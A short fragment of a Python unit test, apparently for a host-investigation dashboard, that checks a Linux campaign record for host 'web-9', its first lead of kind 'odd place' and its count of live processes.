    assert add(desk, "linux", p)["state"] == "done"
    h, = desk.get("/api/campaign").json()["linux"]["hosts"]
    assert h["host"] == "web-9" and h["leads"][0]["kind"] == "odd place" and h["live"]["processes"] == 1
